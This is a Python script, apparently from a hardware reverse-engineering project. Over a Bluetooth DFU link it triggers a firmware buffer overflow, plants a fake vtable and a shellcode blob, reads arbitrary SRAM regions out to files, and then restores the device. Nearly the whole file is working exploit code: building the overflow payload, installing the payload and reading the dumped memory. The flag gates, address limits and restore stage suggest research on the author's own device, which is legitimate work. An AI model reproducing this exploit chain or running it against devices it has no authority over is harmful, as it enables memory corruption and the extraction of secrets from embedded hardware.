#!/usr/bin/env python3
"""Read-only SRAM dump through the proven 2021 overflow hook.

This is the same install/restore mechanism as live_dump.py, but it installs
``ram_shell.bin``, which copies from an absolute SRAM address instead of the
QSPI alias.  It exists for the QSPIC context table at 0x20004AE8 and the
lower 2 KiB of SRAM; neither is reachable through 0x36000000.

Request frame (9 data bytes, one MTU-23 chunk):

    'M' '6' 'R' <addr u32 LE> <len u16 LE>

Only 0x20000000..0x20080000 is accepted.  No flash write, no product-header
write, no DFU, no reboot.

Stages:
    install   overflow + ram_shell install + a 16-byte probe at 0x20000000
    probe     read 16 bytes at --addr
    dump      read --addr/--length to --out
    restore   put the real vtable back and verify the real gate

Examples:
    python3 ram_dump.py --stage install --no-auth --execute \
        --i-understand-ram-write
    python3 ram_dump.py --stage dump --no-auth --execute \
        --addr 0x20004AE8 --length 0x80 --out /tmp/opencode/qspic-table.bin
    python3 ram_dump.py --stage restore --no-auth --execute

SPDX-License-Identifier: MIT
"""
from __future__ import annotations

import argparse
import asyncio
import hashlib
import pathlib
import struct
import sys

HERE = pathlib.Path(__file__).parent
sys.path.insert(0, str(HERE))

import live_dump as ld  # noqa: E402

RAM_START = 0x20000000
RAM_END = 0x20080000


def request(addr: int, length: int) -> bytes:
    return b"M6R" + struct.pack("<IH", addr, length)


def check_range(addr: int, length: int) -> None:
    if addr < RAM_START or length > RAM_END - addr:
        raise ValueError(f"{addr:#x}+{length:#x} is outside SRAM")


async def read_chunk(client, addr: int, length: int, mtu: int,
                     timeout: float, retries: int) -> bytes | None:
    check_range(addr, length)
    if length > ld.MAX_CHUNK:
        raise ValueError(f"chunk {length} exceeds {ld.MAX_CHUNK}")
    for attempt in range(1, retries + 1):
        client.frames.clear()
        if not await ld.one_shot(client, request(addr, length), 0, 0x31, mtu):
            return None

        def match(_tag, body, addr=addr, length=length):
            return (len(body) >= 8 and body[:4] == b"M6R1"
                    and ld.U32.unpack_from(body, 4)[0] == addr
                    and len(body) == 8 + length)

        body = await ld.wait_for_body(client, match, timeout)
        if body is not None:
            return body[8:]
        got = ld.messages(list(client.frames))
        print(f"    chunk {addr:#08x}+{length}: timeout/attempt {attempt}, "
              f"{len(got)} messages", flush=True)
        for tag, body in got[:3]:
            print(f"      tag={tag[0]:02x}{tag[1]:02x} "
                  f"len={len(body)} head={body[:12].hex(' ')}", flush=True)
        await asyncio.sleep(0.3)
    return None


async def read_range(client, start: int, total: int, out_path: pathlib.Path,
                     chunk: int, mtu: int, timeout: float,
                     retries: int) -> bytes | None:
    check_range(start, total)
    buf = bytearray(total)
    pos = 0
    while pos < total:
        n = min(chunk, total - pos)
        data = await read_chunk(client, start + pos, n, mtu, timeout, retries)
        if data is None:
            print(f"ABORT at {start + pos:#08x}+{n}", flush=True)
            return None
        buf[pos:pos + n] = data
        print(f"  {start + pos:#08x}+{n} ok", flush=True)
        pos += n
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(bytes(buf))
    return bytes(buf)


async def install(client, shell: bytes, mtu: int, wait: float) -> bool:
    span = ld.build_span(shell)
    p = ld.cmd32_payload(ld.COUNT, span)
    print(f"install: payload={len(p)} frames={len(ld.split_frames(p, 0, 0x21, mtu))} "
          f"shell={len(shell)} fake_vt={ld.BUF + ld.FAKE_VT_OFF:#x}", flush=True)
    if not await ld.send_frames(client, ld.split_frames(p, 0, 0x21, mtu)):
        print("LINK LOST during overflow", flush=True)
        return False
    await asyncio.sleep(wait)
    got = ld.messages(list(client.frames))
    ok = any(body[:2] == b"\x08\x01" for _t, body in got)
    print("overflow replies:", flush=True)
    for tag, body in got[:3]:
        print(f"  tag={tag[0]:02x}{tag[1]:02x} body={body[:8].hex(' ')}",
              flush=True)
    return ok


async def restore(client, mtu: int, wait: float) -> bool:
    if not await ld.one_shot(client, ld.RESTORE, 0, 0x41, mtu):
        return False
    await asyncio.sleep(wait)
    for value in dict.fromkeys((0, 0x41)):
        client.frames.clear()
        if not await ld.one_shot(client, b"\x01", value, 0x42, mtu):
            continue
        await asyncio.sleep(0.8)
        bodies = [b for _t, b in ld.messages(list(client.frames))]
        if any(b[:2] == b"\x02\x01" for b in bodies):
            print("real gate after restore: OPEN", flush=True)
            return True
    print("restore probe did not return 02 01", flush=True)
    return False


async def run(args) -> int:
    shell = (HERE / "ram_shell.bin").read_bytes()
    key = bytes.fromhex(ld.KEY_FILE.read_text().strip().removeprefix("0x"))
    client = ld.DfuClient(ld.ADDR, key, mtu=args.mtu, timeout=30.0,
                          auth_mode="new", bluez_path=ld.PATH)
    print(f"connect {ld.ADDR} (mtu={args.mtu or 'auto'})", flush=True)
    await client.connect()
    mtu = client.mtu
    print(f"mtu in use: {mtu}", flush=True)
    try:
        if args.no_auth:
            print("skip auth (persisted session token)", flush=True)
        else:
            print("auth (new ECDH)", flush=True)
            try:
                await client.authenticate()
                print("auth OK", flush=True)
            except Exception as exc:  # noqa: BLE
                print(f"auth failed: {exc}", flush=True)
                return 1

        if args.stage == "install":
            if not await install(client, shell, mtu, args.wait):
                return 1
            data = await read_chunk(client, 0x20000000, 16, mtu, args.timeout,
                                    args.retries)
            print("install probe 0x20000000:",
                  data.hex(" ") if data else "FAILED", flush=True)
            return 0 if data is not None else 1

        if args.stage == "probe":
            data = await read_chunk(client, args.addr, 16, mtu, args.timeout,
                                    args.retries)
            print(f"{args.addr:#010x}:",
                  data.hex(" ") if data else "FAILED", flush=True)
            return 0 if data is not None else 1

        if args.stage == "dump":
            data = await read_range(client, args.addr, args.length,
                                    pathlib.Path(args.out), args.chunk, mtu,
                                    args.timeout, args.retries)
            if data is None:
                return 1
            print(f"wrote {args.out}: {len(data)} bytes, "
                  f"sha256={hashlib.sha256(data).hexdigest()}", flush=True)
            return 0

        if args.stage == "restore":
            return 0 if await restore(client, mtu, args.wait) else 1

        raise ValueError(args.stage)
    finally:
        await client.disconnect()
        print("disconnected", flush=True)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage", choices=("install", "probe", "dump", "restore"),
                    required=True)
    ap.add_argument("--addr", type=lambda s: int(s, 0), default=RAM_START)
    ap.add_argument("--length", type=lambda s: int(s, 0), default=0x80)
    ap.add_argument("--out", default="/tmp/opencode/ram.bin")
    ap.add_argument("--chunk", type=lambda s: int(s, 0), default=ld.MAX_CHUNK)
    ap.add_argument("--mtu", type=int, default=23)
    ap.add_argument("--timeout", type=float, default=4.0)
    ap.add_argument("--retries", type=int, default=3)
    ap.add_argument("--wait", type=float, default=0.9)
    ap.add_argument("--no-auth", action="store_true")
    ap.add_argument("--execute", action="store_true")
    ap.add_argument("--i-understand-ram-write", action="store_true")
    args = ap.parse_args()

    if not args.execute:
        print(f"dry run: stage {args.stage}; add --execute to run")
        return 0
    if args.stage == "install" and not args.i_understand_ram_write:
        print("refusing: install writes the proven overflow span in SRAM; "
              "add --i-understand-ram-write", file=sys.stderr)
        return 2
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
